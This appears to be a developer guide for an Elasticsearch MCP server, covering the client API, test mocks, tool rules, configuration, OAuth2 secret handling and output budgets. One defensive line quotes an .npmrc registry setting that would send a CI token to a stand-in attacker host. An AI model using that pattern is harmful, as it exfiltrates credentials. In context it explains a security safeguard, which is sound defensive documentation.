`list_indices` and `list_shards` put their *text* JSON behind `verbose` (default off — the structured payload is where a parser should look); `search` clamps `size` to `MAX_SEARCH_SIZE` (100) and reports the `from` to page with. `list_nodes` deliberately has no `verbose`: nodes number in the tens, so it was never the hazard, and adding a switch there would have been cargo-culting the fix.

### The 9.x client API shape

Three rules that differ from the 7.x client and that every tool follows:

- **Requests are flat** — `search({ index, query, size, highlight })`, `bulk({ refresh: true, operations })`, `indices.create({ index, settings, mappings })`, `reindex({ wait_for_completion: false, source, dest, script })`. The `body` key still exists as a raw escape hatch whose every known field is typed `never`, so **never use it**: staying off it is what keeps `tsc` able to catch a mis-nested request. Where a request object is typed, derive it with `Omit<estypes.XRequest, "body" | "querystring">` rather than from `XRequest["body"]`, which now describes the escape hatch.
- **Responses are unwrapped** — every call resolves to the payload itself, so it is `result.hits`, `response.acknowledged`, `mappingResponse[index].mappings`. The `{ body, statusCode, headers, warnings, meta }` envelope is available only with `{ meta: true }`, which nothing here needs.
- **The generic is the document type, not the response type** — `esClient.search<Record<string, any>>(…)` resolves to `SearchResponse<Record<string, any>>`. This is the one part of the 7.x→9.x move that `tsc` cannot catch: `search<estypes.SearchResponse<…>>(…)` still compiles and types every `_source` as a search response. Re-read a generic call site rather than mechanically dropping its `.body`.

### Tests

- `test/support/mockClient.ts` builds the mocked client. It pre-registers `GET /` with a 9.1.0 payload — not because the product check needs it (that reads the `x-elastic-product` header, which the mock sets on **every** response) but because `info()` is reachable through the tools and an unregistered route answers 404.
- **`@elastic/elasticsearch-mock` is pinned to 2.x**, which is developed against the 9.0.0 client and extends `BaseConnection`. 1.x extended the 7.x client's `Connection`, which 9.x does not export. Its connection is promise-returning — `request(params, options)` — where the 7.x one took a callback, and it does **not** implement `close()`, which `BaseConnection` throws on; the recording subclass implements it as a no-op.
- **`ResponseError` has two class identities under vitest, and the mock compares against the CommonJS one.** The mock turns a resolver's return value into an HTTP failure by testing `payload instanceof ResponseError` against the class it `require`d itself. The 9.x client ships both ESM and CommonJS entry points, which vitest loads as separate module instances, so an error built from the ESM `import` fails that test and **the mock serialises it as a 200 response body** — every failure-path test would then hand a success to a tool and assert it failed. `mockClient.ts` takes `errors` through `createRequire` for exactly this reason. Do not "tidy" that into a normal import.
- That package declares an ESM `export default` in its `.d.ts` while `index.js` is CommonJS, so **no import form is constructable** for TypeScript. The helper declares the surface it uses and casts once — don't "fix" that by re-importing it elsewhere.
- Route patterns go through `find-my-way` 9, which **refuses a wildcard that is not the last character of a route** — `/logs-app-*/_search` cannot be registered. Use a prefix wildcard (`/logs-app-*`): it routes the same requests, the HTTP method still separates `_search` from `_mapping`, and a static route keeps precedence over it. `*` is also a catch-all, so `/_cat/indices/*` swallows `/_cat/indices/log-*`; assert on the captured request's `path` rather than registering two competing routes.
- **Provoke failures with `failEveryRoute(mock)`, not by leaving routes unregistered.** The mock answers an unknown route with 404, and `getIndexTemplate` tolerates 404 on purpose — so an unregistered route makes it look successful. `failEveryRoute` returns a 500 for every path while leaving `GET /` intact.
- **A "not found" fixture must be a real 404.** A resolver returning a plain object is served as **200**, so a fixture written that way exercises none of the 404 handling it names — the cancellation test asserting that `{ ignore: [404] }` survives the options merge would have passed with the merge removed entirely. `failRouteWithBody(mock, route, 404, body)` is the narrower sibling of `failRouteWith`, for the cases where the status code itself is under test.
- **`test/handlerWiring.test.ts` is the only thing that tests the register modules' handlers.** They forward zod-validated fields into tool functions positionally, and a swap between two parameters of the same type compiles — the sharpest case being `reindex`, whose schema is declared `query, script` while the function takes `script, query`. Every tool test calls the function directly and so cannot see the handler at all. It drives real MCP sessions over `InMemoryTransport` against a mocked cluster and asserts the request on the wire.
- **Use `firstRequest(captured)`** rather than `captured.requests[0]`: `noUncheckedIndexedAccess` rejects the raw index, and the helper fails with a message that says the tool sent no request.
- **Tests must not depend on the host.** `test/server.test.ts` points at `http://127.0.0.1:1`, which cannot be bound, so the connection is refused identically everywhere. `localhost:9200` would be wrong precisely because it is this project's documented dev endpoint — a developer running Elasticsearch locally would break the failure-path assertions.
- `test/server.test.ts` is the upgrade guard for `src/server.ts`, which the tool tests bypass. It drives a real MCP session over `InMemoryTransport` and asserts the tool list, that every tool has a description and an object input schema, and that an arbitrary query DSL survives zod validation. That last one is what catches a zod major bump silently tightening a schema. No cluster is contacted.

### Tool descriptions are the calling model's only documentation

They cost context on every session — measured at ~6.4 KB (~1.6k tokens) for the whole `tools/list` response, of which the **schemas are about two thirds**, not the prose. So the rule is not "keep descriptions short", it is: spend words only on what changes a caller's decisions, and claw the budget back from schema verbosity.

What each description must carry, because a caller cannot infer it and gets it wrong otherwise:

- `list_indices` — `pattern` is a wildcard, **not** a regex.
- `reindex` — it is **asynchronous**; the task id is the result, the copy is not done.
- `create_mapping` — it **creates the index** when absent, and cannot change an existing field's type.
- `bulk` — the index is **refreshed**, so documents are searchable at once, and per-document failures do not fail the call.
- `create_index` — it **fails** when the index exists.
- the template tools — they are the **composable** `_index_template` API, and apply only to indices created afterwards.

Do not restate what the tool name already says, and do not prefix a field description with "Optional" — the schema already carries that. `test/server.test.ts` guards the two claims most easily lost.

### Adding a tool

1. Create `src/tools/<name>.ts` exporting `async function <name>(esClient: Client, ...)`.
2. Add it to the re-export block in `src/server.ts`, then register it in the register module matching its blast radius — `dataTools` if it only reads or writes documents, `adminTools` if it is a read-only diagnostic, `destructiveTools` if it destroys anything. Use zod validators with `.describe()` on every field: those descriptions are what the client model reads to decide how to call the tool. For an index or another required identifier, use `indexName(description)` / `requiredText(description, message)` from `src/register/schemas.js` — those nineteen validators were nineteen copies before, and the description stays an argument because the wording differs on purpose (one of them is a guardrail).
3. **If it writes anything**, call `rejectBulkTarget()` first and spread `index` **last** over any free-record argument, after `stripRequestParameters()`. If it can destroy, add it to `DESTRUCTIVE_ANNOTATED` in `test/server.test.ts` with the reason, and — when it is in the default set — to `DESTRUCTIVE_BY_DESIGN` in `scripts/check-mcp-tools.mjs`.
4. Add tests in `test/<name>.test.ts`; add the tool to the `TOOLS` table in `test/toolContract.test.ts` so the never-throws contract is checked for it too, and to the matching list in `test/server.test.ts` (`DATA_TOOLS` / `ADMIN_TOOLS` / `DESTRUCTIVE_TOOLS`) — the gating tests compare those lists against `tools/list` exactly, so a tool registered in the wrong set fails. A write tool goes in the `dangerous` table of `test/destructive.test.ts` too.
5. **Measure it**: a row in `scripts/measure-output.mjs` and a ceiling in `test/outputScale.test.ts`. Ten tools have now been found unbudgeted, the tenth after being explicitly cleared as "fixed-size by construction". "It looks small" is the judgement that was wrong every time.
6. If its handler passes two arguments of the same type, add a case to `test/handlerWiring.test.ts`.
7. Add a check to `scripts/smoke.mjs`.
8. `pnpm run typecheck`, `pnpm test`, `pnpm run build`.

Keep the zod parameter order and the tool function's positional parameter order in sync mentally — they intentionally differ in `reindex` (schema is `query, script`; the function takes `script, query`), which is easy to break silently since both are `Record<string, any>`.

## Conventions & gotchas

- **TypeScript 7** (the native port) builds this project with no source or config changes; `tsconfig.json` keeps `module`/`moduleResolution: Node16`, `strict` and `declaration` as they were.
- **Request bodies and public signatures are typed with `estypes`**, not `Record<string, any>`: `estypes.MappingTypeMapping`, `IndicesIndexSettings`, `QueryDslQueryContainer`, `Script`, and `NonNullable<estypes.XRequest["body"]>` for the bodies. That is what makes a misspelt key (`body.dest.indx`) a compile error instead of a cluster error. Do not widen these back to `any` for convenience.
- **`createClientOptions` takes `ElasticsearchConfigInput` (`z.input`), not `ElasticsearchConfig` (`z.output`).** It validates its own argument, so callers pass the pre-transform shape where `urls` may be a single string. Using the output type there is what forced `as any` at every call site.
- **`exactOptionalPropertyTypes` is deliberately off.** The other five hardening flags (`noUncheckedIndexedAccess`, `noUnusedLocals`, `noUnusedParameters`, `noImplicitReturns`, `noFallthroughCasesInSwitch`) are on. `exactOptionalPropertyTypes` conflicts with the ES client's generated types, which declare optionals without `| undefined`: enabling it buys casts at every boundary, not safety.
- **`.js` extensions are mandatory** on all relative imports (`./src/server.js`, `./tools/search.js`). `module`/`moduleResolution` are `Node16` with `"type": "module"`.
- **`zod` is a direct dependency, on v4.** It used to resolve transitively through `@modelcontextprotocol/sdk`; the SDK now declares it as a non-optional peer (`^3.25 || ^4.0`), so it is pinned here explicitly. Its other peer, `@cfworker/json-schema`, is optional and deliberately absent.
- **zod 4 requires a key schema on records**: `z.record(z.any())` is invalid, it must be `z.record(z.string(), z.any())`. All eight call sites in `src/server.ts` use the two-argument form — reverting one compiles nowhere, but copying the old idiom from an example will.
- **`@types/node` tracks the `.nvmrc` major, not the newest release.** Node 26 exists but is Current, not LTS; `.nvmrc` is on 24 (LTS "Krypton"), so `@types/node` stays on 24.x. Bumping types past the runtime would type-check against APIs the target Node does not have.
- **`build` removes `dist` first.** `tsc` never cleans its `outDir`, so a deleted source left a stale `dist/*.js` that `scripts/smoke.mjs` imports and the Docker build copies.
- **`tsconfig.json` has `include: ["*.ts"]`** — only root-level files are entry points. `src/**` is compiled solely because it is reachable from `index.ts`. A new file under `src/` that nothing imports is never type-checked. `rootDir: "./"` means output is `dist/index.js` + `dist/src/**`, matching the `bin`/`main` entry. `scripts/smoke.mjs` is plain JS and is deliberately outside the build.
- **English throughout.** User-facing strings and comments are English in every file. The project used to mix in Chinese (and shipped a `README.zh-CN.md`); do not reintroduce either.
- **Docs to keep in step.** Feature/config changes need updating in `README.md` and — if a config option changes — `smithery.yaml` (which maps camelCase Smithery config keys onto `ES_*` env vars) and `Dockerfile` env defaults.
- **The Docker image is built and checked in CI, and pushed to GHCR on a tag.** `Dockerfile` is multi-stage: the build stage installs dev dependencies and runs `tsc`, the runtime stage installs `--omit=dev` and copies only `dist/`. It `COPY`s `tsconfig.json`, `index.ts` and `src/` by name rather than `COPY . .`, so a stray local file cannot end up in the image.
- **`.dockerignore` is load-bearing, not hygiene.** CI installs before the Docker build, so without it `node_modules/` and `dist/` from the runner would be copied into the build context and over the image's own. Under pnpm this is worse than a stale tree: `node_modules` is a forest of symlinks into `node_modules/.pnpm`, which does not exist inside the image, so the copy breaks outright rather than merely being wrong.
- **The Node major lives in two places**: `.nvmrc` (used by `setup-node` and the scripts) and the `Dockerfile` base tag, pinned to `node:24-alpine` rather than the floating `node:lts-alpine` so the image runs what the project is type-checked against. Bump them together.
- **`scripts/check-mcp-tools.mjs`** asserts a `tools/list` response holds exactly the 17 default tools, each with a description and an input schema, and that `create_mapping`, `reindex` and `create_index_template` — exactly those three — declare `destructiveHint: true`. It used to assert the default set held *nothing* destructive, which failed the build the moment those three were annotated honestly: a check that was pressure to keep them mislabelled. Both directions matter now — a fourth destructive tool in the default set fails, and so does one of the three losing the hint. CI pipes a three-line JSON-RPC handshake into the container and runs it, which is what proves the image serves the protocol rather than merely building. It reads any response file, so it works against `node dist/index.js` locally too.
- **pnpm only, and one lockfile.** `packageManager: "pnpm@11.22.0"` pins the version; `pnpm-lock.yaml` is the only lockfile, and `.dockerignore` blocks `package-lock.json` and `yarn.lock` from the build context so a stray one cannot reach it. Installing with npm writes a second lockfile that nothing reads and a flat tree nothing was tested against — pnpm's isolated layout is stricter, so a dependency that is used but not declared fails here and would have passed under npm.
- **pnpm ignores auth settings in a project `.npmrc`,** by design: a repository could otherwise write `registry=https://attacker.example/${CI_TOKEN}/` and exfiltrate the token during resolution. So the repo's `.npmrc` carries only `@agrica:registry=…`, no `_authToken` line — one there would be silently dropped, not merely redundant.
- **Publication authenticates through the environment, not a file.** `release.yml` runs `env "pnpm_config_//npm.pkg.github.com/:_authToken=$PACKAGES_TOKEN" pnpm publish`, the file-free form pnpm added in 11.6. The registry is encoded in the variable *name*, which is the trusted part — nothing in the repository can point that credential at another host. The registry actually published to comes from `publishConfig` in `package.json`. `NODE_AUTH_TOKEN` and `setup-node`'s `registry-url` are kept as a fallback: that npmrc is user-level, so pnpm does expand it. Verified locally with `pnpm config get`, which returns the value with the variable set and `undefined` without.
- **`pnpm publish` needs `--no-git-checks` in CI.** A tag push checks out a detached HEAD, and pnpm refuses to publish from one. The flag is in `release.yml` for that reason, not as a way around a dirty tree.

### Configuration

`ES_HOST` (comma-separated for multiple nodes → `nodes[]` for failover/load balancing), `ES_API_KEY`, `ES_USERNAME`/`ES_PASSWORD`, `ES_CA_CERT` (→ `tls.ca`; **`tls`, not `ssl`** — the 9.x client has both names but `ssl` sits on `NodeOptions`, per node, so assigning it client-wide compiles against nothing and leaves the certificate unused; the 7.x client called the client-wide one `ssl`). Each has an un-prefixed legacy fallback (`HOST`, `API_KEY`, `USERNAME`, …) kept for backward compatibility. Auth precedence: API key wins; basic auth applies only when *both* username and password are non-empty.

`ES_REQUEST_TIMEOUT`, `ES_MAX_RETRIES` and `ES_MAX_RESULT_BYTES` are numeric. A malformed value is reported to stderr and ignored rather than fatal: refusing to start because `ES_MAX_RETRIES=three` would take the session down over a setting with a sane fallback. **`readNumber` takes a `min` for that reason, not only a finiteness check.** It used to test `Number.isFinite` alone, so `three` degraded as documented while `-1`, `3.5` and `0` passed through and were refused by zod's `.int().positive()` instead — which is fatal, through `main()`'s catch. The asymmetry was accidental: nothing makes `-1` a more meaningful retry count than `three`, and on a stdio server a fatal startup is a dead entry in the client's server list. The minima mirror the schema's own bounds (`maxRetries` allows 0, the other two do not), because the loader must never hand zod a value zod will reject. `loadConfigFromEnv()` returns `ElasticsearchConfigInput`, not the validated type, precisely so an unset number can come back `undefined` and let zod's `.default()` stay the single place each default is written.

### OAuth2, the third authentication factor

`ES_OAUTH_TOKEN_URL`, `ES_OAUTH_CLIENT_ID`, `ES_OAUTH_CLIENT_SECRET` (or
`..._SECRET_FILE`), `ES_OAUTH_SCOPE`, `ES_OAUTH_AUDIENCE`,
`ES_OAUTH_AUTH_STYLE`. `src/auth/oauth2.ts` obtains a `client_credentials` token;
`src/auth/clientSource.ts` attaches it. Design record:
`docs/superpowers/specs/2026-08-24-oauth2-client-credentials-design.md`.

- **The injection point is `base.child({ headers: { authorization: "Bearer <token>" } })`, memoised per token — and it must be the header, not `auth`.** `child()` merges its options over the parent's and then calls `prepareHeaders(options.headers, options.auth)`, which assigns `authorization` **only if one is not already present** (`BaseConnection.js:188`). A parent carrying `auth: { apiKey }` has already put its own `authorization` into the inherited options, so `child({ auth: { bearer } })` is *silently ignored* and the request goes out as the API key — the wrong identity, which is the failure this module exists to prevent. Verified, and `test/clientSource.test.ts` asserts it. The child shares the parent's connection pool, so a rotation opens no socket. Do not "simplify" this into rebuilding the client, and do not inject per request through a Proxy: the token is only available asynchronously while the client's methods are called synchronously.
- **Precedence is OAuth2, then API key, then basic — and when OAuth2 wins the base client is given *no* `auth` at all.** That is a safety property, not tidiness: if the bearer path breaks, the request must fail with a 401 rather than quietly succeeding as whatever identity `ES_API_KEY` names. Startup logs which factor is in force and which were ignored, because silent precedence is how the wrong identity ships.
- **A partial OAuth2 block is fatal at startup.** The loader builds the block as soon as *any* `ES_OAUTH_*` variable is set, so a forgotten one is a zod error rather than a silent fallback. This is deliberately the opposite of how a malformed `ES_MAX_RETRIES` is treated: that has a safe default, a substituted identity has not.
- **`ES_OAUTH_TOKEN_URL` must be `https://`**, loopback excepted, and there is no override flag. The exposure is the client secret in the clear, not SSRF — the URL comes from the operator.
- **The secret is trimmed from both sources**, because a pasted secret carries a newline and a file written with `echo` always does; untrimmed it yields `invalid_client` and nothing pointing at why.
- **Nothing logs the token or the secret** — and the module said so while copying one. `error_description` is response body, it is free text the provider writes, and several providers echo the form they received into it: reproduced end to end against a stub issuer, `client_secret=hunter2-…` reached both the tool result and the startup log, from the function whose docblock promised the body is never copied. It is redacted three ways now, in decreasing order of how much they are relied on — **by identity**, since this module holds the secret and can replace every occurrence exactly; then `client_secret=…` and `assertion=…` scrubbed by pattern, for a provider that echoes a mangled copy; then capped, because it is unbounded and lands in the model's context. `error`, the §5.2 code, is a closed vocabulary and is carried whole.
- **`clientRunner` is where an acquisition failure is caught.** Handlers run *outside* the tool's own error handling, so a rejected token request would otherwise reach the SDK as a JSON-RPC error instead of an `isError` result. `toolError` separately enriches a 401/403 with the `error` and `scope` of its `WWW-Authenticate` header — two named fields, never the header set — which is what stands in for the retry this server does not do: a retry cannot conjure a missing scope, a message can name it.
- **No un-prefixed fallback**, for the `USERNAME` reason below with worse consequences.
- **The token URL may not carry credentials.** `new URL("https://id:secret@idp/token")` parses and passed the scheme check; `fetch` then refuses to construct the request with a `TypeError` naming the whole URL, and that message travels through `clientRunner` into a tool result — carrying the client secret into the calling model's context and the startup log, in the module whose stated rule is that nothing logs the secret. Userinfo of any kind is now a zod error, and the error does not echo it.
- **A rejected bearer is dropped, not re-sent.** `expires_in` says when the provider *intends* a token to die, not when it stops working: a revocation, a rotated signing key or a withdrawn scope leaves the cache holding a token the cluster refuses, and every call for the rest of that hour carried it. `toolError` marks the result with `_meta.authRejected` — a tool catches its own errors, so a marker is the only alternative to matching message text — `clientRunner` reads it, and `ClientSource.rejected(token)` drops both the cached token and the child client carrying it in a header.

    Two things about that were wrong for a release. **A 403 is not by itself a rejection of the credential**: it is what Elasticsearch answers when the identity is fine and simply lacks a privilege on that index, the commonest error a read-only key produces — so dropping the token fetched an identical one that failed identically, measured at one provider round trip per call, forever. `isCredentialRejection` counts a 401 always and a 403 only when the response carries a `WWW-Authenticate` challenge, which is how an OAuth resource server says `insufficient_scope` (RFC 6750 §3.1) and is precisely what a `security_exception` does not carry. The 403 *hint* is deliberately not narrowed with it: naming the scope costs nothing either way. And **`rejected` takes the token that was rejected**, read at dispatch: it used to drop whatever was cached when the rejection was handled, so two overlapping calls were enough for a stale 401 to take the live token with it and no provider under concurrency ever kept one. `rejected` and `tokenInUse` are a union rather than two optionals, so a source carrying half the pair is a type error rather than a silent no-op — which is exactly what the first test of this was. It does **not** retry, for the reason the `WWW-Authenticate` scope goes into the message rather than into a retry loop.
- **A credential crossing the network in the clear is named at startup.** Without it the startup line reads reassuringly — `Auth: OAuth2 client_credentials as … via https://idp` — while the bearer it obtains goes to the cluster unencrypted on every call, replayable for the token's lifetime by anyone on that path. `plaintextNodes()` excepts loopback, so this project's own documented dev endpoint stays quiet and the warning does not become noise. **It returns `url.origin`, not the URL**: a node may carry its own credentials — `http://elastic:hunter2@es.internal:9200` is a spelling the client accepts — and the caller prints what it returns to stderr, so the raw form put the cluster password into the startup log from the one warning whose entire subject is a credential that must not be seen. Its inverted twin is `nodesCarryCredentials()`: userinfo in a node URL sets none of `apiKey`, `username`/`password` or `oauth`, so the one spelling that puts a password on the wire most directly was the one spelling that produced no warning at all.

`ES_INSTANCE_LABEL` is free text and purely cosmetic — it becomes `serverInfo.title` (`Elasticsearch 9.x — production`) and is echoed to stderr at startup. It exists because a real `mcpServers` block usually declares this server once per cluster, and without it a client shows two identically named servers. It has no effect on behaviour: do not make anything depend on it, in particular not the destructive gate, which is `ES_ALLOW_DESTRUCTIVE` and nothing else.

`ES_ADMIN_TOOLS`, `ES_ALLOW_DESTRUCTIVE`, `ES_ECS_TOOLS` and `ES_ESQL_TOOLS` accept `true` or `1` (case-insensitive, trimmed); anything else, unset included, is off. They deliberately have **no un-prefixed fallback** — an ambient `ADMIN_TOOLS` deciding whether deletes are reachable is exactly the `USERNAME` hazard below, with worse consequences.

Note when developing on Windows: `process.env.USERNAME` is always set by the OS, so the legacy `USERNAME` fallback silently picks up your Windows account name. It's harmless today only because the password stays empty and the `username && password` guard fails — keep that guard intact.

**And the pair must be resolved from one tier, which it was not.** Each half fell back independently, so an operator who set `ES_PASSWORD` and forgot `ES_USERNAME` sent the real cluster password under their Windows account name — to the cluster, and into its audit log. `basicAuthFromEnv()` takes both from whichever tier supplies both, or neither.

`readNumber` also has a **maximum**, not only a minimum, and for the same reason the minimum was added: the loader must never hand zod a value zod will reject, because a zod error here is fatal through `main()`'s catch and a fatal startup on a stdio server is a dead entry in the client's server list. Only the low half of the domain was closed, so `ES_MAX_RESULT_BYTES=1e21` walked past `Number.isFinite` and died at `.int()`.

Config is validated lazily: `ConfigSchema.parse()` runs inside `createClientOptions()`, so a missing or malformed `ES_HOST` surfaces as a zod URL error at startup via `main()`'s catch (`Server error: ...`).

### Behavioral details worth knowing

- **`search` coerces `from` as well as `size`, and reads `hits.total` through the shared helper.** `size` was coerced with `Number()` because the schema is a free record; `from`, two dozen lines below, was not — and `"10" + 100` is `"10100"`, a paging hint off by a factor of a hundred in the sentence whose whole job is to say how to ask for the next page. It also held a fourth inline copy of `hitTotal`, which disagreed with the shared one: it advised `track_total_hits: true`, the trade `src/tools/hitTotal.ts` exists to argue against.
- `search` auto-injects a `highlight` block over every `text` field (`<em>` tags), and highlighted fields are rendered before the remaining `_source` fields. Four rules, each of which was a defect before it was a rule:
  - **A caller-supplied `highlight` is left alone**, and then no mapping request is made at all — the caller has already said what to highlight. It used to be overwritten silently: a request carrying `pre_tags: ["**"]` reached the cluster with `["<em>"]`.
  - **The mapping walk recurses** (`src/tools/mappingFields.ts`), so `kubernetes.pod.name` is highlighted by its dotted path, as is a `text` multi-field such as `process.command_line.text`. Reading top-level `properties` only meant the feature mostly did not fire on the logging mappings it existed for.
  - **The mapping is cached per client**, for the life of the process, keyed through `unwrapClient()` — every tool call arrives behind a fresh cancellation wrapper, so keying on the object the tool was handed would never hit. The accepted cost is a field added mid-session going unhighlighted until restart; the hits and counts are unaffected.
  - **A wildcard or alias unions the mappings returned.** The response is keyed by the concrete indices it resolved to, so the old `body[index]` lookup found nothing for exactly the callers most likely to want highlighting.
  - Selecting `type === "text"` is what excludes a `dense_vector`, which Elasticsearch cannot highlight — by construction, rather than by a list of excluded types that someone has to maintain.
- **`hits.total` is a floor, and four tools printed it as a count.** Elasticsearch stops counting at `track_total_hits` — 10 000 by default — and says so through `relation: "gte"`, so a window matching three million events answered `10000 matching events`. `error_summary` was the sharpest instance: that capped headline sat directly above `terms` bucket counts, which are *not* capped, so the result contradicted itself with no way to tell which half to trust. `src/tools/hitTotal.ts` renders `at least 10000` and adds one sentence naming the ceiling. **Surface change** on `search`, `search_logs`, `error_summary` and `trace_request`, only above the ceiling. `track_total_hits: true` was the wrong fix: on a logging cluster it turns a cheap top-N into a full count on every call, to produce a number the caller usually did not ask for.
- **A window that cannot contain anything is refused.** `since` and `until` are validated one at a time, so each can be well formed while the pair describes nothing; Elasticsearch accepts an inverted range and answers zero hits, which is the one answer a model reads as a fact about the world rather than about its question. `invertedWindow()` decides only the pairs it can order *without reading the clock* — two durations by magnitude, two absolute dates directly — because a tool that reads the clock is a tool whose tests depend on when they run. A zero-width window gets its own message: a bare date is midnight, so "that day" needs the next date as `until`.
- **`trace_request`'s span comes from aggregations, not from the timeline.** It read the first and last of the returned hits, which are capped at `limit` (200), so a 5 000-event trace reported the latency of its opening 4% under a heading a model reads as the request's duration. `min`/`max` over `@timestamp` cost nothing — the same documents are already being scanned — and are exact whatever `limit` is. Its `hops` and `levels` `terms` aggregations now read `sum_other_doc_count`, the only reliable signal that buckets were dropped; a chain missing its 26th service used to look exactly like a chain of 25. `log_histogram`'s per-bucket breakdown does the same with `+N other`, so each row's arithmetic closes on its own.
- **`log_histogram` refuses an interval it cannot answer.** `min_doc_count: 0` materialises every bucket between the first and last matching event, so the count is the width against the window and has nothing to do with the event count: `since: "3650d", interval: "1s"` asks for 315 million. Two things about the ceiling were wrong and are worth not re-deriving. It is **10 000 by this tool's choice, not the cluster's**: `search.max_buckets` defaults to **65 536** on 9.x — read off a live cluster — so citing it as the cluster's limit was six times out. The real bound is the byte budget, where 10 000 rows is roughly 400 KB against 32 KiB. And the guard was built on `windowMinutes`, which read `2d` but not `now-2d` — `resolveBound` accepts both and turns the first into the second, so `since: "2d"` was refused while `since: "now-2d"` went through and came back a `too_many_buckets_exception` at 172 800. A guard the documented alternative spelling walks around is not a guard. Only a caller-supplied interval can reach the ceiling — `suggestInterval` aims at thirty.
- **`search_logs`'s pagination hint steps back a millisecond.** `until` becomes `lte`, so handing back the oldest timestamp shown asked for a page including the event already read, and every event sharing that millisecond. The hint says why, so the step does not read as an off-by-one.
- `bulk` uses `refresh: true`, so imported docs are immediately searchable; a *partial* failure is reported per document rather than failing the call. **Three surface changes, all of them things it used to report as successes.** It refuses a target `rejectBulkTarget` rejects — it was the one write tool in the always-on set with no target guard, and its action lines carry `_index` per document, so `logs-*` does not fail, it creates an index literally named `logs-*`. It refuses an `idField` holding anything but a string or a number: `doc[idField]` is `unknown` and `String({})` is `"[object Object]"`, so a composite key — what a caller reaches for when no single field is the id — gave every document the same `_id` and they overwrote one another; reproduced at 20 documents, of which the cluster kept one while the tool reported twenty successes, because each `index` operation really did succeed. Falling back to `JSON.stringify` would be the same wrong answer in another form. That one was found by `typescript/no-base-to-string` — `tsc`, the whole suite and a manual audit had all missed it, which is the argument for the linter existing. And **0-of-N is now a failure**: every document rejected with `isError` unset told the calling model the import worked.
- `reindex` uses `wait_for_completion: false` and returns a task ID for `GET _tasks/<id>`. **Two surface changes.** It defaults to `op_type: "create"`, so a document whose id already exists in the destination is a version conflict rather than a silent overwrite — pass `overwrite` to get the old behaviour. And a `script` is refused when it touches `ctx` outside `ctx._source`: the Painless reindex context exposes `ctx._index`, `ctx._id`, `ctx._routing`, `ctx._version` and `ctx.op`, which together are a write primitive against any index on the cluster, from a tool whose stated blast radius is two named indices.
- `create_index_template` sends `create: true` unless `overwrite` is set, **asks whether the name is taken before writing**, and refuses any pattern that matches every index. Three corrections there. The pattern guard was a set of two literals, so it compared spellings rather than reach and let `**` through: measured on 9.1.0, `index_patterns: ["**"]` applied `number_of_replicas: 7` at priority 900 to a fresh, unrelated index. It tests `/^[*?]+$/` now, so `***` and `?*` are the same decision as `*`. `_all` stays in it, but not for the reason it was there: the cluster refuses `_all` outright — "index pattern [_all] must not start with '_'" — so it is kept because a caller who writes it means "everything", not because it works. And the "already exists" branch was a regex over cluster prose; it is a pre-flight `getIndexTemplate` now, because what the caller needs told is not that the name is taken but that this call replaces rather than merges. Keying on `error.type` instead was tried and was **wrong**: a duplicate answers `400 illegal_argument_exception`, the same type an invalid pattern gets, so that version would have turned the branch off in silence — the message match survives, narrowed to the race the pre-flight cannot cover. Writing a template is a total replacement rather than a merge, so an existing name silently losing its `lifecycle` block was a cluster-policy change reported as a success. The `template` object is now passed through whole — it used to be rebuilt from `settings`, `mappings` and `aliases`, which dropped `lifecycle` and every other key composable templates have gained.
- **`delete_by_query` does the same, and this is a correctness fix rather than a preference.** Run synchronously it blocked until Elasticsearch finished; past the request timeout it reported `Error: Request timed out` while the cluster carried on deleting — telling the model a destructive operation had failed while it was succeeding, and inviting a retry against a moving target. It returns a task id; the deleted count now lives in the task document, so `get_task` is where it is read. **Surface change:** the result no longer carries a count.
- `bulk` caps `documents` at `MAX_BULK_DOCUMENTS` (1000) and takes `refresh`, defaulting true. Always-refreshing is right for the small interactive import a model makes — it can verify its own work — and wrong for a bulk load, where forcing a refresh per batch is the expensive part.
- `create_mapping` creates the index if it doesn't exist, otherwise calls `putMapping`, and always echoes the resulting mapping back. `IndicesExistsResponse` is declared as `boolean`, so `indices.exists()` returns `false` on a 404 instead of throwing — the explicit `<boolean>` generic the 7.x client needed is gone, and adding one back is now a compile error. `putMapping` takes the mapping's own fields spread alongside `index`, not nested.
- `get_mappings` answers with a **flattened field listing** — one `path: type` line per leaf field, dotted, nested and multi-fields included — and the raw mapping as trimmable detail. **Surface change**, and the reason is the same as everywhere else: it used to return the whole mapping pretty-printed and nothing else, unbudgeted, which is around 80 KB on a thousand-field logging index. It was the one unbounded tool in the default set that the first output-budget pass missed, because it had never been measured.

  It was not the only one. A second pass measured every tool that returned a bare `{ content }` and found **eight more**, six of them in the default set, each of which was fixed the same way — summary kept, blob chunked into detail, trim announced. The figures, all against fixtures now in `scripts/measure-output.mjs` and `test/outputScale.test.ts`:

  | Tool | Set | Before | Scenario |
  |---|---|---|---|
  | `get_document` | default | 2 000 125 B (61x) | one 2 MB document |
  | `get_aliases` | default | 218 980 B (6.7x) | 5 000 aliased indices |
  | `list_tasks` | admin | 211 971 B (6.5x) | 3 000 running tasks |
  | `explain_allocation` | admin | 160 422 B (4.9x) | 100 nodes x 8 deciders |
  | `create_mapping` | default | 77 976 B (2.4x) | echoing a 1 000-field mapping |
  | `get_index_template` | default | 57 183 B (1.7x) | 500 templates, 500 fragments |
  | `elasticsearch_health` | default | 52 417 B (1.6x) | `includeIndices` over 365 daily indices |
  | `get_task` | default | unbounded | the task status printed verbatim |

  Two of these are worth more than their byte count. `get_task` is on the path of every asynchronous operation this server starts — `reindex` and `delete_by_query` both end by telling the caller to call it — so it was the one unbounded tool that the two most careful tools recommend. And `elasticsearch_health` had *already been measured*, at 12 242 bytes, and looked fine: `dailyIndices` named its rows `logs-2025.${i%12+1}.${i%28+1}`, whose period is lcm(12, 28) = 84, so a "year of daily indices" carried 365 rows under 84 distinct names. `_cat/indices` returns an array and never noticed; `_cluster/health` returns `indices` keyed **by name**, so `Object.fromEntries` collapsed the fixture and under-measured by 4.3x. `test/outputScale.test.ts` now asserts the fixture's own distinctness before measuring anything against it — a fixture that quietly shrinks is worse than no fixture, because it reports a tool as within budget when it is not.
- `get_index_template` passes `{ ignore: [404] }`, so a missing named template yields the "No template found" message instead of an `Error:` fragment. Elasticsearch answers 404 there, not an empty list — without the option that friendly message was unreachable code.
- `list_indices` passes `pattern` straight to `cat.indices`, so it is an ES **wildcard** (`log-*`), defaulting to `*` — the tool description used to claim regex support, and `test/server.test.ts` now fails if that claim comes back. It requests `bytes: "b"` and reads the dotted keys `docs.count` / `store.size`: the camelCase aliases in `estypes` are type-level only and `undefined` at runtime.
